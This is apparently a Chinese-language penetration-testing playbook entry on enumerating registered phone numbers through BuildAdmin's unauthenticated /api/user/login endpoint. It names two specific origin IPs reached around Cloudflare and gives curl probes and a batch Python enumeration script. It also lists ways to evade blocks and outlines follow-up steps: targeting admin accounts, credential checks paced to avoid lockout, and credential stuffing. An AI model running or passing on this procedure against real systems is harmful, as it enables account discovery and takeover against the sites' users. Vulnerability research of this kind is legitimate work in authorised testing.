# BuildAdmin /api/user/login 未认证账号存在性枚举（msg 二分 + leftLoginCount）

关联条目：`origin-ip-direct-buildadmin-appinfo-unauth-config-leak`（同源站定位与 CF 530/1016 绕过方式，
本条目只讲登录面的枚举 oracle，不重复 appInfo/home 配置泄露与注册面）。

## 适用面
- BuildAdmin（PHP/ThinkPHP）+ Vue SPA 的交易所/金融仿站，用户端接口族在 `/index.php/api/user/*`。
- 登录接口 `POST /index.php/api/user/login`，form-urlencoded，参数 `server` / `mobile` / `password`。
- 实测无图形验证码；响应头 `X-Rate-Limit-Limit / Remaining / Reset` 全为 0。
- 存在一处短窗口“请不要重复提交”重复提交拦截（同参数连发时偶发），不是 429 限速。

## 前置条件
1. 源站可达。CF 前置域回 530 `error code: 1016 (Origin DNS error)` 时，先按上面的关联条目用裸 IP
   （本例阿里云 HK 段 47.239.4.190 / 47.238.203.16，互为镜像）直连。
2. 无需账号、Cookie、Token、验证码。
3. 本机有 HTTP 代理时**必须** `--noproxy '*'` / `ProxyHandler({})`，否则会拿到代理页造成假阴性。
4. 每个候选手机号只打 **一次** 错误口令：命中已注册账号会消耗其 `leftLoginCount`。
   不要用真口令做“顺便验证”，避免把目标账号锁死。

## 信号表（实测原文）
| 输入 | 响应 | 判定 |
|---|---|---|
| `mobile=18888888888&password=Zz9wrongpw!` | `HTTP 200`，80B，`{"code":0,"msg":"密码不正确","time":1794277597,"data":{"leftLoginCount":7}}` | 号码已注册；该账号剩余 7 次尝试 |
| `mobile=13900000001&password=Zz9wrongpw!` | `HTTP 200`，83B，`{"code":0,"msg":"帐户不存在","time":1794277600,"data":{"leftLoginCount":null}}` | 未注册 |
| `mobile=19900000000&password=Zz9wrongpw!` | 同上 `帐户不存在` / `leftLoginCount:null` | 未注册（第三点交叉） |

两条信号字节数也不同（80 vs 83），可作为第二判据。

语义要点：
- `leftLoginCount` 只对**已存在**账号返回整数，对不存在账号恒为 `null`。
  它既是存在性判据，也直接泄露“这个账号还能被试几次”。
- `18888888888` 是 BuildAdmin 安装器预设的管理员手机号（通用默认值，多数仿站部署没改）。
  返回“密码不正确”只证明**该号码已注册**；“它是管理员”属约定推断，需要后台侧/其它证据复核，
  不要单凭此条断言管理员身份。

## 单条定型（curl）
```bash
IP=<ORIGIN_IP>

# 基线：预设管理员手机号
curl -sS --noproxy '*' -D - \
  -H 'Content-Type: application/x-www-form-urlencoded' \
  -H 'Accept: application/json' \
  --data 'server=1&mobile=18888888888&password=Zz9wrongpw!' \
  "http://$IP/index.php/api/user/login"

# 对照：明显不存在的号码
curl -sS --noproxy '*' \
  -H 'Content-Type: application/x-www-form-urlencoded' \
  --data 'server=1&mobile=13900000001&password=Zz9wrongpw!' \
  "http://$IP/index.php/api/user/login"
```
先跑这两条确认二分成立，再批量。

## 批量脚本
```python
#!/usr/bin/env python3
# BuildAdmin /api/user/login 账号存在性枚举
# 用法: python3 buildadmin_login_enum.py mobiles.txt
import sys, json, time, urllib.request, urllib.parse

BASE     = "http://<ORIGIN_IP>"                  # 源站，例 http://47.239.4.190
ENDPOINT = "/index.php/api/user/login"
PROBE_PW = "Zz9wrongpw!"                         # 固定错误口令；绝不要用真口令
INTERVAL = 1.0                                   # >=1s，避开“请不要重复提交”短窗口拦截

opener = urllib.request.build_opener(urllib.request.ProxyHandler({}))  # 强制不走代理

def probe(mobile):
    body = urllib.parse.urlencode(
        {"server": 1, "mobile": mobile, "password": PROBE_PW}).encode()
    req = urllib.request.Request(
        BASE + ENDPOINT, data=body,
        headers={"Content-Type": "application/x-www-form-urlencoded",
                 "Accept": "application/json"})
    with opener.open(req, timeout=15) as r:
        raw = r.read().decode("utf-8", "replace")
    try:
        j = json.loads(raw)
    except Exception:
        return "PARSE_ERR", raw
    msg  = j.get("msg", "")
    left = (j.get("data") or {}).get("leftLoginCount")
    if msg == "密码不正确":
        return "EXISTS", left
    if msg == "帐户不存在":
        return "ABSENT", left
    return "OTHER:" + msg, left

if __name__ == "__main__":
    with open(sys.argv[1]) as f:
        nums = [l.strip() for l in f if l.strip()]
    for m in nums:
        status, left = probe(m)
        print(f"{m}\t{status}\tleftLoginCount={left}", flush=True)
        time.sleep(INTERVAL)
```

输出示例：
```
18888888888    EXISTS   leftLoginCount=7
13900000001    ABSENT   leftLoginCount=None
```

## 报出线
- 同一接口对“存在账号 + 错口令”与“不存在账号”返回**稳定且可区分**的 `msg`（以及 `leftLoginCount` 整数/null）
  ⇒ 未认证即可判定手机号是否已注册，构成账号枚举 oracle。
- 同时拿到 `leftLoginCount`（剩余尝试次数）⇒ 额外的登录策略信息泄露。
- `18888888888` 返回 EXISTS ⇒ 预设管理员账号标识命中（结论止于“该号码已注册”）。

## 失败时的常见原因
- **两个信号文案一样**：该版本未区分存在性，或参数名不是 `mobile`。
  试 `username` / `account` / `email`；也可以从 `/index.html` 引用的 JS 包里 grep 登录字段名。
- **`{"code":303,"msg":"请先登录！","data":{"type":"need login"}}`**：路由前缀不对。
  试 `/api/user/login`、`/index.php/api/user/login`；`/api/user/*` 全 404 而 appInfo 正常时，
  从 JS bundle 里 grep `api/` 找真实前缀。
- **偶发“请不要重复提交”**：BuildAdmin 短窗口重复提交拦截，隔几秒重试即可，不是限速、不是封禁。
- **出现图形验证码**：该部署开了 captcha，先按验证码条目处理，再枚举。
- **响应像代理页 / 另一台主机**：本地代理按 Host 分流，必须 `--noproxy '*'`；必要时换出口复核。
- **源站只开 443**：改 `https://` 并 `--resolve` 保留 SNI，必要时 `-k`。
- **出口被黑洞**：换出口 IP（同类目标已有分段封禁先例）。

## 后续利用方向（授权与时间盒内）
1. 先枚举出管理员/运营账号（`18888888888` 及号段内规律号），再做**低频**凭据校验；
   `leftLoginCount` 给的是每次尝试后剩余额度，可用来避免把账号打锁。
2. 配合同源站的注册面（`/api/user/register`，硬门槛仅短信验证码）与 `appInfo/home` 配置泄露，
   拼出完整业务面；注册面细节见关联条目，不在此重复。
3. 枚举结果可直接作为“用户名清单”喂给后续弱口令/撞库检测，但必须先确认目标侧锁定时长。
